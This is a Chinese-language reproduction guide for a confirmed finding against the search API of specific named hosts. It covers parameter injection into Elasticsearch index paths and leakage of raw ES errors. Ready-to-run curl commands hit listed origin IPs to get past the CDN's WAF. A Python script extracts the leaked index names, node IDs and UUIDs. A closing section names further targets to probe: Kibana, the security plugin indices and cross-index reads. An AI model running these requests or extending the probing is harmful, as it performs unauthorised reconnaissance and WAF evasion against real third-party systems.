# 资讯搜索接口 lang 参数拼接 Elasticsearch 索引路径 + ES 原始错误整体回显

来源：task#236 / finding_id=3221（confirmed）；实测目标 https://api.turstatic.com（对外 https://www.truoux.org 同构）

## 1. 前置条件

- 无需任何凭据 / Cookie / Token / 签名头。
- **必须直连**：`curl --noproxy '*'`（Python 用 `requests(trust_env=False)` 或 `urllib ProxyHandler({})`）。平台 mitm 代理会改写/截断响应，是本类目标最常见的假阴性来源。
- WAF 只挂在 CDN（CloudFront）层，用 `--resolve` 打源站最稳：
  - 源站 IP：`13.228.139.150`、`18.140.18.236`（两 IP 响应逐字节一致）
  - 对外域名 `https://www.truoux.org/api/v1/search` 与 `https://api.turstatic.com/api/v1/search` 走同一后端，返回相同响应，CDN 侧不拦。
- 响应统一信封：`{"took":N,"total_count":N,"offset":N,"page_size":N,"data":[...],"errcode":0}`；失败时 `errcode=9999`，`errmsg` 里内嵌 **Elasticsearch 原始响应 JSON（字符串形式）**。
- 响应体带 UTF-8 BOM，Python 解析用 `encoding='utf-8-sig'`。

## 2. 接口与参数

```
GET /api/v1/search?q=<关键词>&lang=<语种>&offset=<N>&page_size=<N>
```

- 真实参数名是 `q`（不是 keyword / query）。
- `lang` 被直接拼成 ES 索引名：`all-<lang>`，**没有白名单映射**；支持逗号与 `*` 通配，等于把 ES 索引寻址面开放给外部输入。
- 内部请求形如：`POST /all-<lang>/_search?ignore_unavailable=true`
- 索引族（实测 13 语种 de/en/es/fr/id/ja/ms/pt/th/tr/vi/zh/zh-cht × 4 族 + 5 个系统索引）：
  `all-*`、`news-*`、`post-analysis-*`、`post-indepth-*`、`.kibana_1`、`.opendistro-security` 系、`.plugins-ml-*`

## 3. 复现步骤（四发定性）

```bash
H=api.turstatic.com; IP=13.228.139.150
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(--noproxy '*' -sk --resolve $H:443:$IP -A "$UA")
```

### 步骤 0 —— 基线（证明接口活着、参数名正确）

```bash
curl "${C[@]}" "https://$H/api/v1/search?q=btc&lang=en&offset=0&page_size=20"
```

期望：`HTTP 200`，约 `11025B`，`total_count=3952`，`data` 为真实新闻条目，`errcode=0`。

### 步骤 1 —— 证明 lang 被拼进 ES 索引路径

```bash
curl "${C[@]}" "https://$H/api/v1/search?q=btc&lang=zh&offset=99999&page_size=20"
```

期望：`HTTP 200`，约 `1667B`，`errmsg` 内出现

```
Search request failed for POST /all-zh/_search?ignore_unavailable=true with status 400 (BadRequest): ...
```

→ 用户输入构成了后端 ES 的索引路径，而非语种到索引的白名单映射。

### 步骤 2 —— 主判据：逗号 + 通配 + 越界 offset 触发 ES 原始错误整体回显

```bash
curl "${C[@]}" "https://$H/api/v1/search?q=btc&lang=en,*&offset=99999&page_size=20" -o es.json
```

期望：`HTTP 200`，约 `39720B`；`errmsg` 长度约 `37973B`，首段为

```
Search request failed for POST /all-en%2C*/_search?ignore_unavailable=true with status 400 (BadRequest):
{"error":{"root_cause":[{"type":"query_shard_exception","reason":"No mapping found for [time_published] in order to sort on","index":".kibana_1","index_uuid":"..."},...],
 "type":"search_phase_execution_exception", "failed_shards":[{"shard":0,"index":"all-en","node":"3C4W8_cuTjaROw18HBeAew", ...}]}}
```

同时含 `Result window is too large, from + size must be less than or equal to: [10000] but was [100019] ... [index.max_result_window]`。

一次响应里可提取（本环境实测）：

- **57 个**唯一 `"index"` 值：5 个系统索引 `.kibana_1` / `.opendistro-job-scheduler-lock` / `.opendistro_security` / `.plugins-ml-config` / `.plugins-ml-jobs`，加 `all-*` / `news-*` / `post-analysis-*` / `post-indepth-*` 各 13 语种；
- **2 个** ES `node`：`3C4W8_cuTjaROw18HBeAew`、`jTh9BqvsSS-bskL-DvJOoA`；
- 5 个 `index_uuid`、`max_result_window` 配置口径、内部 REST 路径与 `ignore_unavailable=true` 参数。

提取脚本：

```bash
python3 - <<'EOF'
import json, re
m = json.load(open('es.json', encoding='utf-8-sig'))['errmsg']
print('errmsg_len', len(m))
print('indexes', sorted(set(re.findall(r'"index":"([^"]+)"', m))))
print('nodes  ', sorted(set(re.findall(r'"node":"([^"]+)"', m))))
print('uuids  ', sorted(set(re.findall(r'"index_uuid":"([^"]+)"', m))))
print('paths  ', sorted(set(re.findall(r'POST (/[^ ]*_search[^ ]*)', m))))
EOF
```

### 步骤 3 —— 边界：索引被寻址但不返回文档

```bash
curl "${C[@]}" "https://$H/api/v1/search?q=btc&lang=en,users&offset=0&page_size=20"
# → 200 / 77B / {"took":6,"total_count":0,"offset":0,"page_size":20,"data":[],"errcode":0}

curl "${C[@]}" "https://$H/api/v1/search?q=btc&lang=zz&offset=99999&page_size=20"
# → 200 / 81B / total_count=0，无 ES 错误回显（ignore_unavailable=true 静默跳过未知索引）

curl "${C[@]}" "https://$H/api/v1/search?q=btc&lang=..%2F..%2F&offset=99999&page_size=20"
# → 200 / 81B / total_count=0，同上
```

→ 尝试寻址 `.kibana_1` / `.opendistro_security` / `users` 等索引均未读出文档，**不升级为跨索引数据读取**，本条定性为「参数拼接 + 信息泄露」（medium）。

## 4. 判据汇总（三条同时成立）

1. 基线 `q=btc&lang=en&offset=0` → 200 且 `total_count > 0`；
2. `lang=zh` 时 `errmsg` 内内部请求路径变为 `/all-zh/_search`（lang 直控索引名）；
3. `lang=en,*&offset=99999` 时 `errmsg` 出现 `status 400 (BadRequest)` + ES 原生 `error/root_cause/failed_shards` 结构，并列出多个 `"index"` 名。

## 5. 常见假阴性原因

| 现象 | 原因 | 处理 |
|---|---|---|
| 响应被截断/改写、curl code=000 | 走了平台/本机 mitm 代理 | 必加 `--noproxy '*'`；Python `trust_env=False` |
| 无错误回显、结果正常 | `offset` 不够大，`from+size ≤ 10000` | 用 `offset=99999&page_size=20`（100019）越过 `index.max_result_window` |
| `lang=*` 返回 `total_count=0`（78B） | 通配符被接受但空集（不稳定表现） | 改用 `lang=en,*`，或多语种逗号组合；勿以单发 `lang=*` 判死 |
| `lang=zz` / `lang=..%2F..%2F` 返回空 | `ignore_unavailable=true` 静默跳过未知索引 | 这是边界，不是漏洞不存在 |
| Python `json.load` 抛 JSONDecodeError | 响应带 UTF-8 BOM | `open(..., encoding='utf-8-sig')` |
| 打 CDN 被拦 | 同类站点可能把 WAF 挂在 CDN 且规则更严 | 用 `--resolve host:443:<源站IP>` 直连源站（源站 IP 需另行测绘） |

## 6. 影响与后续可打点

- **参数化缺陷**：外部输入直接构成后端 ES 索引路径，`lang=*`、`lang=en,*` 均被服务端接受（`/all-*`、`/all-en%2C*`），是可被外部操纵的后端查询寻址面。
- **信息泄露**：ES 原始错误（索引名、node ID、index_uuid、`max_result_window` 配置、内部 REST 路径）原样回显给未认证客户端。
- 泄露的 `.kibana_1` / `.opendistro_security` / `.plugins-ml-config` 表明该 ES 集群同时承载 Kibana 与 OpenDistro 安全插件 → 后续可针对 Kibana 面板、ES 快照/scroll 面、跨索引读取做定向探测（本环境直接寻址这些索引返回空，未打通）。

## 7. 证伪条件

若把 `lang` 改成任意值（`*`、`en,*`、`zz`）内部 `_search` 路径都不变，或 `offset` 越界不再回显 ES 原始响应，则本结论不成立。实测 `lang=zh` 使内部路径变为 `/all-zh/_search`、`lang=en,*` 使错误中列出 57 个索引，证伪不成立。